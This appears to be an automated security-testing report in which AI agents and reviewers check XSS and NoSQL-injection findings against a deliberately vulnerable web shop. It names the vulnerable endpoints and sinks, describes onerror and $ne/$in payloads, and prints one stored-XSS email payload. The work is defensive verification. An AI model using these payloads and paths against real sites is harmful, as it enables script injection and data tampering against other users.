Follow-up question: Does the syntax-error response in step 2, compared against a balanced-quote baseline returning 200, constitute a valid error-based boolean confirmation that the input is parsed as code rather than merely reflected, independent of the unresolved true/false predicate split?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-097"></a>
<details>
<summary>T-097: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 9
  path: /rest/products/reviews
  hypothesis: The id field in POST /rest/products/reviews is used unvalidated as _id in findOne/update, so a NoSQL
    operator like $ne matches an arbitrary review instead of none, while a literal non-matching id returns 404.
- step: 12
  path: /rest/products/reviews
  hypothesis: The id field in POST /rest/products/reviews is used unvalidated as _id in findOne/update; a NoSQL
    $in/$nin operator can match a real review while a non-matching literal cannot, producing a status/text difference.
- step: 17
  path: /rest/products/reviews
  hypothesis: The id field in POST /rest/products/reviews is used unvalidated as _id in findOne/update; a NoSQL
    $in operator can match a real review (producing a like-count update, 200) while a non-matching literal returns
    404, for account-2 which has not yet liked this review.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 10, where control 'baseline #1' got HTTP 404: the path or the baseline does not reach the handler
Experiment without proof: the controls stopped at step 14, where control 'true #1' was refused (HTTP 403)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The search component binds the q query parameter via bypassSecurityTrustHtml into innerHTML without sanitization. Sending an img onerror payload in the q parameter executed JavaScript in the shop origin, with alert() called with the required marker value, proving DOM XSS.
```

**Other observations** (not verified)

```text
Derived request: GET /#/search, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:179 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
Derived request: GET /#/hacking-instructor, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:183 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Needs-attention after 2 of 2 correction rounds and 3 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-035-dom-xss-from-search-query-trusted-as-html-http-1.png`, `evidence/T-035-dom-xss-from-search-query-trusted-as-html-http-2.png`, `evidence/T-035-dom-xss-from-search-query-trusted-as-html-http-3.png`.

```text
Repeated issues without improvement; correction loop stopped.

Open issues:
- T-035: The composed HTTP image's request/response excerpt is a plain 'GET / HTTP/1.1' with no q parameter and the response is a generic 200 OK with no marker or payload visible anywhere.
- T-035: The actual application screenshot showing the alert dialog with the executed marker (the decisive visual proof) was not sent to the model (sent_to_model:false), so a reader cannot visually verify execution; the only image shown is the comp…
- T-035: The 'Why this proves it' text asserts 'The browser showed a dialog with the Verifier's random marker,' but neither the shown image nor the shown excerpt contains that dialog or the marker text, leaving a gap between the claim and the visib…
```

</details>

<a id="details-t-006"></a>
<details>
<summary>T-006 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
The /#/search?q= route reflects the q parameter into innerHTML without sanitization, allowing arbitrary HTML/script execution. A payload <img src=x onerror=alert(...)> was navigated to via browser_check and the alert executed with the required marker value, confirming DOM XSS.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-006 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-002
```

</details>
<details>
<summary>T-006: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: time.
```

</details>

<a id="details-t-032"></a>
<details>
<summary>T-032: test plan, the test agent's explanation, evidence review</summary>

**Other observations** (not verified)

```text
Own test record: created with POST /api/Feedbacks, declared in server.ts, a request outside this finding's file (VER-008).
Prerequisite read: GET /rest/captcha, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /api/Feedbacks/9, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: GET /#/about, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:90 registers this page for a component of frontend/src/app/about/about.component.ts
Derived request: POST /api/Feedbacks, resolved from the source for the write the agent sends or names. Reason: server.ts:432 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-033"></a>
<details>
<summary>T-033: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The POST /api/Users write stored a payload containing an onerror-based script (`<img src=x onerror=alert('vrf200b013f'.concat('b560d2fa'))>@test.com`) in the email field of a newly created user, as confirmed by the 201 response reflecting the stored value (step 5). The administration.component.ts source read (step 8) confirms user.email is passed through bypassSecurityTrustHtml and bound via innerHTML, matching the finding's described sink. However, two browser_check attempts against /#/administration as admin-1 (steps 6 and 7) did not report payload execution: execution_contexts was empty and no dialog fired in either run. The likely cause is that the newly created user (id 26) is not visible on the first page of the paginated admin user table, so the vulnerable DOM binding for that specific record was never rendered during the check window, and the browser tool cannot paginate/click to reach it. Budget constraints (remaining decisions) do not allow further iteration to get this record onto a visible page or to find a GET route to reposition it. No execution was observed, so confirmed is not supported, but the stored payload and the sink code are both verified - only the final rendering/triggering step is unconfirmed due to tooling limits (no click/pagination capability).
```

**Other observations** (not verified)

```text
User created via POST /api/Users with marker payload in email field, stored and reflected in 201 response (step 5).
Source confirms user.email bound via bypassSecurityTrustHtml + innerHTML in administration.component.ts (step 8).
Two browser_check attempts on /#/administration as admin-1 showed no execution (steps 6,7), likely because the new user record is not on the default visible page of the paginated table and browser_check cannot paginate/click to reach it.
Own test record: created with POST /api/Users, declared in server.ts, a request outside this finding's file (VER-008).
Derived request: GET /#/administration, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:80 registers this page for a component of frontend/src/app/administration/administration.component.ts
Derived request: POST /api/Users, resolved from the source for the write the agent sends or names. Reason: server.ts:438 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). POST /api/Users stored an onerror-based payload in the email field; 201 response confirms persistence of the unsanitized value.
QA interpretation from review 1. Step 8 (observed). Source read confirms user.email is piped through bypassSecurityTrustHtml and bound via innerHTML in administration.component.ts, matching the finding's sink.
QA interpretation from review 1. Step 6 (open). browser_check on /#/administration as admin-1 showed no execution_contexts/dialogs; plausibly because the new user (id 26) is not rendered on the default paginated page, not because the sink is inert.
QA interpretation from review 1. Step 7 (open). Repeat browser_check with longer wait also showed no execution; confirms the lack of execution is consistent across attempts but does not resolve whether it's a pagination/visibility issue versus a disproof of the sink.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-034"></a>
<details>
<summary>T-034: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
A product was created via POST /api/Products with an onerror-based payload containing the required marker expression, and GET /rest/products/search confirms the raw unsanitized description is stored and returned verbatim (steps 6,9), consistent with the finding's claim that descriptions are trusted as HTML. However, three browser_check attempts against the Angular search page (/#/search?q=...) did not show the payload executing (executed:false, no execution_contexts, no dialogs) across repeated attempts with increased wait time (steps 7,8,10). The sink in search-result.component.ts:113 fires on bypassSecurityTrustHtml binding, which may only render when the product detail dialog is opened via a click, a UI interaction browser_check cannot perform (no click capability). Without an observed execution in the proof browser, confirmation is not possible, and the lack of execution could stem from this tool limitation rather than an absent vulnerability.
```

**Other observations** (not verified)

```text
Stored description contains literal attacker-supplied markup unsanitized (step 9).
browser_check cannot simulate the click needed to open the product detail dialog where innerHTML binding allegedly occurs.
Three browser_check navigations to the search results page did not show payload execution.
Own test record: created with POST /api/Products, declared in server.ts, a request outside this finding's file (VER-008).
Prerequisite read: GET /rest/products/search, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: GET /#/search, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:179 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
Derived request: GET /#/hacking-instructor, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:183 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
Derived request: POST /api/Products, supported by recorded step 2. Reason: server.ts registers POST /api/Products as isAuthorized; create product with XSS description to prove stored sink
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (observed). POST /api/Products with account-1 stored an onerror-based payload containing the marker verbatim in the description field, establishing the attacker-controlled input reaches storage unsanitized.
QA interpretation from review 1. Step 9 (observed). GET /rest/products/search returns the same raw, unescaped payload, confirming the server serves unsanitized HTML back to clients consistent with the claimed trust boundary failure.
QA interpretation from review 1. Step 7 (open). Three browser_check attempts on /#/search with increasing wait times showed no execution_contexts or dialogs, leaving unconfirmed whether the bypassSecurityTrustHtml sink actually fires, since the sink is reported to trigger only inside a product detail dialog opened by a click the browser_check tool cannot perform.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-078"></a>
<details>
<summary>T-078: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding requires setting a custom 'true-client-ip' request header to inject the stored XSS payload via saveLoginIp.ts. The http_request tool schema offers no mechanism to set arbitrary custom headers (only role, method, path, params, json, form), and the environment explicitly states custom headers are unavailable as a tool capability. Without the ability to send this header, the write that would store the payload cannot be performed, and the rendering view for lastLoginIp was never served/identified either. GET /rest/saveLoginIp confirms the endpoint exists and returns the current lastLoginIp value (observed as a plain IP, '172.18.0.1', with no injected content), but this is just a baseline observation, not proof the vulnerability is absent or present. Missing capability (custom headers) prevents testing this finding's actual attack vector, so per policy this is reported as inconclusive rather than a negative result.
```

**Other observations** (not verified)

```text
GET /rest/saveLoginIp returns 200 with lastLoginIp field reflecting a real client IP, confirming the endpoint and field exist.
No tool capability exists to set the 'true-client-ip' header required to trigger the unsanitized code path at saveLoginIp.ts:32.
The rendering view for lastLoginIp (the actual XSS sink) was never located/served, per the finding's own stated unknowns.
Prerequisite read: GET /rest/saveLoginIp, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: GET /rest/saveLoginIp, resolved from the source before the test. Reason: server.ts:656 registers it for a handler of routes/saveLoginIp.ts
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 2. Step 5 (open). Baseline GET to /rest/saveLoginIp as account-1 returned the current lastLoginIp as a plain IP (172.18.0.1) with no injected content; this only establishes the endpoint exists and returns the current stored value, not whether the header-injection path is reachable or blocked by the tool.

Step 5 only re-issued a baseline GET without any header injection attempt, and still did not test whether http_request supports a headers parameter to send 'true-client-ip'. The prior feedback round explicitly asked for a trial call with a headers field before concluding the capability is unavailable; this was not done.
Follow-up question: Can you issue an http_request call to GET /rest/saveLoginIp with an explicit headers field containing true-client-ip set to the challenge payload, to empirically confirm whether the tool accepts custom headers, rather than relying on the unchanged assumption?

No check_prerequisite call was made to determine whether httpHeaderXssChallenge is enabled in the running configuration, which the proof_contract explicitly requires before concluding the path is untestable.
Follow-up question: Can you call check_prerequisite to determine whether httpHeaderXssChallenge is active in this running target before finalizing an inconclusive verdict?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-080"></a>
<details>
<summary>T-080: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding describes document.write(userData) in data-export.component.ts without sanitization, which is a real sink. However, proving exploitation requires injecting markup into a stored field the export includes (review message/author or memory caption) and then rendering the exported response in the browser proof. The controller repeatedly refused the review-creation write (PUT /rest/products/:id/reviews) as not an evidenced route/resource for this finding, despite it being read directly from server.ts route declarations and routes/createProductReviews.ts. No other injection input for export-included stored data was available within the allowed evidence. Without the ability to store the payload, no browser_check could show the marker executing, so the XSS cannot be proven for this finding under the current tool constraints.
```

**Other observations** (not verified)

```text
document.write(this.userData) at data-export.component.ts:72 directly writes server-sourced userData without encoding (source-confirmed sink).
dataExport route (routes/dataExport.ts) builds userData from reviews.message/author, memories.caption, order fields â€” any stored unescaped markup there would execute on export.
Attempts to derive/send the review-creation write that would store a payload were refused by the controller as outside this finding's declared routes/resources (steps 8-11), so the stored-XSS chain could not be exercised.
No GET-only path exists to store attacker content for this finding; the needed write capability was unavailable within the allowed evidence.
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). Only one write path to reviewsCollection (createProductReviews.ts) was located via search_source; this establishes the review-message route as the sole candidate the agent examined, but does not establish that no other stored-field route (e.g. memory caption) exists or was examined.
QA interpretation from review 1. Step 8 (open). PUT /rest/products/:id/reviews was refused as not an evidenced/allowed route for this finding; the question of whether a different stored field (memory caption) with an in-scope route could carry the payload remains open.

The export includes three stored fields that could carry attacker markup: review.message/author, memory.caption, and username. The agent only pursued the review-creation route (PUT /rest/products/:id/reviews), which was repeatedly and correctly refused as out of scope for this finding. It never attempted to find or use the memory-upload route, even though routes/dataExport.ts shows memories[].caption is written into the exported userData and then into document.write without escaping.
Follow-up question: Is there a registered route (e.g. a memory/photo upload endpoint) that lets an authenticated user set the memory caption field, and if so was it checked against this finding's evidenced resources before concluding no injection input exists?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-081"></a>
<details>
<summary>T-081: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The sink at last-login-ip.component.ts:40 uses bypassSecurityTrustHtml on payload.data.lastLoginIp from the JWT, which would execute HTML if present. However, the only server-side write path (routes/saveLoginIp.ts) derives lastLoginIp from the 'true-client-ip' request header, which is then run through security.sanitizeSecure (sanitize-html) unless the httpHeaderXssChallenge is enabled and the exact literal iframe payload is sent. The http_request tool available in this session does not support setting custom request headers, so there is no way to supply a crafted true-client-ip value to reach the sink. No other write route sets lastLoginIp. Without the ability to set that header, the prerequisite for testing this chain cannot be met, and no proof (or disproof) via browser execution can be obtained.
```

**Other observations** (not verified)

```text
Source confirms the sink (bypassSecurityTrustHtml on lastLoginIp from JWT) would execute arbitrary HTML if it reached the token unsanitized.
The only identified write path is routes/saveLoginIp.ts, which reads the value from the 'true-client-ip' HTTP header, not from any JSON/form body field.
Server-side sanitizeSecure (sanitize-html) is applied to that header value unless httpHeaderXssChallenge is enabled, in which case only one exact literal payload bypasses it.
The available http_request tool has no parameter for custom headers, so the true-client-ip header cannot be set in this session, preventing any test of the write path.
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 3 (observed). saveLoginIp.ts shows that unless the httpHeaderXssChallenge is enabled, lastLoginIp is passed through security.sanitizeSecure before being stored, which could neutralize simple HTML/script payloads.
QA interpretation from review 1. Step 7 (open). Search for isChallengeEnabled did not determine whether httpHeaderXssChallenge is actually enabled in the running target instance, leaving the sanitization bypass condition unverified.
QA interpretation from review 2. Step 3 (observed). saveLoginIp.ts sets lastLoginIp from the true-client-ip header, sanitizing it via sanitizeSecure unless httpHeaderXssChallenge is enabled and the exact iframe literal is sent.
QA interpretation from review 2. Step 5 (open). sanitizeSecure's actual stripping behavior against a script/HTML payload was not empirically tested against the live instance; whether it fully neutralizes attacker HTML before storage remains unconfirmed by execution.

The inconclusive verdict rests entirely on the claim that 'the http_request tool available in this session does not support setting custom request headers,' but no step actually attempted an http_request with a custom true-client-ip header to confirm this limitation. The agent only read source and searched text; it never exercised check_prerequisite or http_request to test whether headers can be set.
Follow-up question: Did you actually attempt an http_request with a custom 'true-client-ip' header (even a trivial value) to confirm the tool rejects or strips custom headers, rather than inferring this limitation without testing it?

No request was sent to authenticate as a test identity and call /rest/saveLoginIp, no resulting JWT was decoded to see what lastLoginIp value actually lands in the token, and no browser_check was performed against the last-login-ip component. The proof contract requires browser_check observation of marker execution; that step was never attempted even partially.
Follow-up question: Can you log in, call GET /rest/saveLoginIp with any true-client-ip header value you can set, then decode the resulting token to confirm whether lastLoginIp is attacker-influenced at all, before concluding the chain is untestable?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-082"></a>
<details>
<summary>T-082: test plan, the test agent's explanation, evidence review</summary>

**Other observations** (not verified)

```text
Evidence rendering stopped at the execution deadline; screenshots may be missing.
Derived request: GET /#/track-result, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:191 registers this page for a component of frontend/src/app/track-result/track-result.component.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: time.
```

</details>
